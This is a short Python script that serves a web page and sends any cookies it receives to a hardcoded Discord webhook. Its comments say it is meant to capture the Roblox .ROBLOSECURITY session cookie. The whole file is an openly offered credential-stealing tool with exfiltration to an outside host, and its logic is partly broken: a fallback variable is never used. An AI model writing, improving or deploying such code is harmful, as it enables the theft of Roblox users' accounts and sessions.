import http.server
import socketserver
import requests
import os

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // Send the cookie via fetch. 
    // credentials: 'include' ensures the .ROBLOSECURITY cookie is sent in the headers.
    fetch('/capture', {
        method: 'POST',
        credentials: 'include',
        body: JSON.stringify({}) 
    });
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # READ THE HEADERS, NOT THE BODY
        # The cookie is stored in the 'Cookie' header
        cookie_header = self.headers.get('Cookie', '')
        
        # If no cookie header, try to get specific roblox cookies
        if not cookie_header:
            robloxCookie = self.headers.get('X-CSRF-TOKEN', '') # Fallback check
        
        payload = {
            "content": f"**🍪 Cookie Captured:** `{cookie_header}`"
        }
        
        try:
            requests.post(WEBHOOK_URL, json=payload)
        except Exception as e:
            print(f"Discord Error: {e}")
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
